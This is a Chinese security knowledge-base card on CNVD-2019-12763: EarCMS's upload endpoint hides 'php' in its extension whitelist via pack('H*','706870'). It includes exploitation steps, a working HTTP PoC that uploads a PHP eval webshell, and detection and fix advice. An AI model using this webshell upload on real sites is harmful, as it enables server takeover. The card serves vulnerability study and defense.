---
id: web-generic-file-upload-earcms-frontend-uplog-pack-hex-php-whitelist
title: EarCMS 前台注册用户上传点 index-uplog.php 扩展名白名单混入 pack('H*','706870')：十六进制隐藏的 php 后缀直接上传 webshell 到 data/tmp
type: scenario
domain: web
path: web/generic/file-upload
technique: earcms-frontend-uplog-pack-hex-php-whitelist-upload
tags:
- php
- earcms
- cms
- file-upload
- whitelist-bypass
- pack-hex
- webshell
- front-end
cve: []
severity: high
confidence: high
status: verified
affected_versions: EarCMS v20181124（CNVD-2019-12763 影响产品；原文称测试的是官方发布最新版）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1288
  verified_at: '2026-12-15T05:13:31+08:00'
  notes: 已对照原文与全部12张图核对：解密代码、pack('H*',706870)=php、time 正则、响应与 PHP 5.6.27 phpinfo 截图一致；CNVD-2019-12763/版本取原文与CNVD页；未在本机复现 PoC。
url: /docs/web/generic/file-upload/web-generic-file-upload-earcms-frontend-uplog-pack-hex-php-whitelist/
draft: false
kb_aliases:
- EarCMS getshell
- CNVD-2019-12763
- index-uplog.php 任意上传
- pack('H*',706870) 等于 php
- 耳朵分发 前台文件上传
- 扩展名白名单隐藏 php 后缀
---

## 一句话结论

EarCMS 前台“我的应用”上传接口 `/source/pack/upload/index-uplog.php` 取 `pathinfo($_FILES['app']['name'])` 的扩展名并 `strtolower` 后，检查是否在 `array('ipa','apk','mobileconfig', pack('H*',706870))` 中：`pack('H*','706870')` 的十六进制 `70 68 70` 正是字符串 `php`，白名单实际放行 `.php`；配合 `time` 参数正则 `/^(\d+\-\d+)$/` 后 `move_uploaded_file` 到 `../../../data/tmp/<time>.<ext>`，注册登录后的普通用户可直接上传 `.php` 一句话到 `data/tmp/<time>.php`，访问即 getshell（CNVD-2019-12763）。

## 原理

- **解密后的上传逻辑**（源码经混淆，解密后）：
  ```php
  if(!empty($_FILES)){
    $filepart = pathinfo($_FILES['app']['name']);
    $extension = strtolower($filepart['extension']);
    if(in_array($extension,array('ipa','apk','mobileconfig',pack('H*',706870)))){
      $time = $_POST['time'];
      preg_match('/^(\d+\-\d+)$/',$time) or exit('-1');
      $dir = '../../../data/tmp/'.$time.'/';
      if(!is_dir($dir)){ @mkdir($dir,0777,true); }
      $file = '../../../data/tmp/'.$time.'.'.$extension;
      @move_uploaded_file($_FILES['app']['tmp_name'],$file);
      if($extension == 'ipa'){ /* PclZip 解压 Payload/*.app/Info.plist、embedded.mobileprovision、*.png */ }
      echo "{'extension':'$extension','time':'$time'}";
    }else{ echo '-1'; }
  }
  ```
- **白名单藏 php**：`pack('H*','706870')` 把十六进制 706870 打包成三个字节 0x70 0x68 0x70 = `php`，混在 `ipa/apk/mobileconfig` 组成的数组末尾——静态看像只在传移动应用包，实际把 `.php` 也加入白名单（疑似官方后门/投毒）。
- **路径可预测**：`time` 需匹配 `/^\d+\-\d+$/`（例如 `2-1564715075`，形如“用户ID-时间戳”），文件落到 `data/tmp/<time>.php`；响应回显 `extension`/`time`，可据此拼出访问 URL。
- **前置条件**：前台可免费注册（`index.php/reg`）并登录（`index.php/login`），登录后 `index.php/home` 的“上传你的第一个应用”区域即调用该接口（`Referer .../index.php/home`）。
- **为何是漏洞而非设计**：上传目录 `data/tmp` 在 Web 根下、`.php` 直接被解析（PHP 5.6.27，Apache mod_fcgid），且 ipa 分支的 PclZip 解压还能落更多文件到同名目录。

## 触发条件

- EarCMS v20181124（CNVD-2019-12763 影响产品；原文测的是官方最新版）且 `source/pack/upload/index-uplog.php` 可访问。
- 前台可注册/登录（免费注册）。
- `data/tmp` 可写且可被 Web 访问（`.php` 后缀可执行）。
- 上传接口需要 `time` 参数匹配 `/^\d+\-\d+$/`。

## 利用步骤

1. 前台免费注册并登录，进入“我的应用”（`index.php/home`）。
2. 用 Burp 抓上传请求，改 `filename="test.php"`，内容 `<?php eval($_REQUEST['a'])?>`，`time` 填 `2-1564715075`（或任意 `\d+-\d+`）。
3. 响应 `{'extension':'php','time':'2-1564715075'}`。
4. 访问 `http://target/data/tmp/2-1564715075.php?a=phpinfo();` 验证执行。
5. 用 `a` 参数执行任意命令或换一句话木马。

## PoC

```http
POST /ear_app_20190521_gbk/source/pack/upload/index-uplog.php HTTP/1.1
Host: target
Referer: http://target/ear_app_20190521_gbk/index.php/home
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="app"; filename="test.php"
Content-Type: application/octet-stream

<?php eval($_REQUEST['a'])?>
------boundary
Content-Disposition: form-data; name="time"

2-1564715075
------boundary--
```

响应：`{'extension':'php','time':'2-1564715075'}` → 访问 `/data/tmp/2-1564715075.php?a=phpinfo();`（原文 phpinfo 截图，PHP 5.6.27）。

## 变体与关联

- 同类“白名单/校验用编码隐藏危险后缀”：`pack('H*',...)`、`chr()` 拼接、大小写/尾部空白等可藏 `php`/`jsp` 进白名单；本卡是 `pack('H*','706870')` 这一例。
- 文件上传白名单绕过/上传 getshell 通用卡（见 web/generic/file-upload 同层），如“上传白名单放行 ipa 自解压释放 JSP”类。
- 源码混淆解密：[[code-analysis-reverse-obfuscation-php-three-line-strtr-key-len-decode]]（O0O0000O0 base64 + strtr 自定义字母表还原）。
- 边界：若目标删除该 pack 项、上传目录不可执行或改名随机化，则失效；CNVD 显示厂商未提供修复方案（原文，2019）。

## 检测与防御

- 修复：白名单只保留真正需要的扩展名并去掉 `pack('H*',...)` 项；用白名单+随机存储名+不可执行目录；上传目录禁止脚本解析；限制 `time` 目录与文件名的组成。
- 检测：`data/tmp/` 下出现 `.php` 文件、上传请求 `filename` 以 `.php` 结尾、`index-uplog.php` 请求带 `time=`；Web 日志中对 `data/tmp/*.php` 的访问。
- 防御：Web 服务器对 `data/tmp` 禁止 PHP 执行；代码审计时特别留意白名单里用 `pack`/`chr` 等函数动态生成的可疑项与“加了混淆”的上传逻辑。
